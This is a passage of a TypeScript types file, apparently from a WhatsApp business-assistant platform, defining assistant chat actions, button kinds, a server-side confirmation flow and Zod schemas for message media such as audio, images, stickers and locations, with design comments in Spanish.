  | { type: "navigate"; to: string }
  /** Resalta un elemento con un globo explicativo (coach mark). */
  | { type: "highlight"; target: string; text: string }
  /** Botón dentro del chat, para lo que REQUIERE un clic del dueño. */
  | { type: "button"; label: string; kind: AssistantButtonKind; payload?: string }
  /**
   * E2.d — pide confirmar en el chat algo que cuesta dinero o borra datos.
   *
   * Solo viajan el id y el TEXTO que se le muestra al dueño: los argumentos de la acción
   * quedan guardados en el servidor. Lo que se ejecuta al confirmar es exactamente lo que se
   * leyó, no lo que mande el navegador.
   */
  | { type: "confirm"; id: string; texto: string }
  /**
   * Un caso de soporte: la tarjeta con el CÓDIGO que el dueño tiene que poder leer aunque el
   * modelo no lo repita en su texto (o aunque la ronda siguiente del modelo falle). `respondido`
   * marca la respuesta del equipo que llega a su conversación con Convi.
   */
  | { type: "ticket"; codigo: string; estado: "abierto" | "respondido"; titulo?: string }
  /**
   * L1 — una PROPUESTA que Convi hizo por iniciativa propia. Solo viaja el id: la acción vive en
   * `convi_nudges.payload`, en el servidor. La UI pinta «Aplicar» (con `etiqueta`), «Después» y «No me
   * interesa»; `estado` lo completa el servidor al leer el hilo (sin él, se asume abierta).
   */
  | { type: "propuesta"; id: string; etiqueta?: string; estado?: "open" | "applied" | "later" | "dismissed" | "expired" | "informed" }
  /** La UI recarga el avance del montaje (tras un cambio que lo mueve). */
  | { type: "checklist_refresh" }
  /** Celebración corta al completar un paso del montaje. */
  | { type: "celebrate"; step: string };

/**
 * Qué hace el botón al tocarlo. `whatsapp` y `pago` son los dos casos que NO pueden
 * ocurrir sin clic; `interno` navega dentro del panel y `externo` abre un enlace.
 * `whatsapp_test` abre Canales YA en modo de prueba: es la diferencia entre "anda a
 * Canales y aprieta Probar" y dejarlo probando.
 */
export type AssistantButtonKind = "whatsapp" | "whatsapp_test" | "pago" | "interno" | "externo";

/** Respuesta de `POST /assistant/message`. */
export interface AssistantTurn {
  reply: string;
  mode: string;
  wrote: boolean;
  qa?: { passed: boolean } | null;
  actions: AssistantAction[];
}

// ============================================================
// Señales del EMBUDO hacia Meta Ads (COP Etapa 4)
// ============================================================

// M1 — el catálogo de hitos y la decisión viven en `./marketing-capi.ts` (`HITOS_DEL_EMBUDO`,
// `decidirSenalDelEmbudo`, `decidirEntregaDelEmbudo`). Acá había un segundo catálogo con tres
// hitos y un solo evento por hito, que es exactamente lo que su propio comentario advertía que no
// había que tener: con dos copias, el día que alguien renombre un evento la mitad de las señales
// sale con el nombre viejo y Meta las cuenta como otro evento. Se borró al unificarlos.

/** Proveedor con que se sella en `integration_events` que un hito ya se informó. */
export const CAPI_FUNNEL_PROVIDER = "capi_funnel";

// ============================================================
// Medios de un mensaje (tanda D del chat) — contrato ÚNICO para los dos paneles
// ============================================================

/**
 * QUÉ MEDIO TRAE UN MENSAJE, ya masticado por la API.
 *
 * El `payload` crudo del webhook se sigue devolviendo (TuBot lo usa y no se toca), pero
 * obliga a cada panel a saber que una imagen entrante vive en `payload.image.id`, una saliente
 * en `payload.mediaId` y un sticker en `payload.sticker.id`. Esa lógica estaba copiada en los
 * endpoints de la API y faltaba entera en la bandeja de Conversia.
 *
 * `media` se DERIVA en la API a partir de `type` + `payload`: no se guarda en la base, así que
 * no hay migración ni riesgo de quedar desincronizado con el crudo. Los dos paneles tipan
 * contra este mismo esquema.
 */
export const MessageMediaKindSchema = z.enum([
  "audio",
  "image",
  "sticker",
  "video",
  "document",
  "location",
  "contacts",
]);
export type MessageMediaKind = z.infer<typeof MessageMediaKindSchema>;

export const MessageMediaSchema = z.object({
  kind: MessageMediaKindSchema.nullable(),
  /** Ruta RELATIVA del endpoint que sirve el archivo; null si este medio no se descarga. */
  url: z.string().nullable(),
  mime: z.string().nullable(),
  filename: z.string().nullable(),
  caption: z.string().nullable(),
  /** Stickers de WhatsApp: los animados son webp con varios cuadros. */
  animated: z.boolean().nullable(),
  /** Duración del audio en segundos, para pintarla ANTES de descargar el archivo. */
  durationSec: z.number().nullable(),
  /** Solo audio: el texto que dejó la transcripción (= body cuando payload.transcribed). */
  transcript: z.string().nullable(),
  location: z
    .object({ lat: z.number(), lng: z.number(), name: z.string().nullable(), address: z.string().nullable() })
    .nullable(),
  contacts: z.array(z.object({ name: z.string(), phones: z.array(z.string()) })).nullable(),
  /** Reacciones recibidas SOBRE este mensaje (D1 las escribe en payload.reactions). */
  reactions: z.array(z.object({ emoji: z.string(), at: z.string().nullable() })).nullable(),
});
export type MessageMedia = z.infer<typeof MessageMediaSchema>;

/** Código que devuelve la API cuando Meta ya no tiene el archivo. La UI lo distingue de un error. */
export const MEDIA_EXPIRED = "MEDIA_EXPIRED" as const;

// ============================================================
// M1 — medición del embudo de Conversia hacia Meta (reglas puras)
// ============================================================
// Vive en su propio archivo porque es un camino SEPARADO del CAPI por tenant: los eventos del
// embudo van al conjunto de datos de la PLATAFORMA y nunca tocan una credencial de cliente.
export * from "./marketing-capi.js";

// ============================================================
// M3.3 — el celular del registro (reglas puras)
// ============================================================
export * from "./telefono-registro.js";
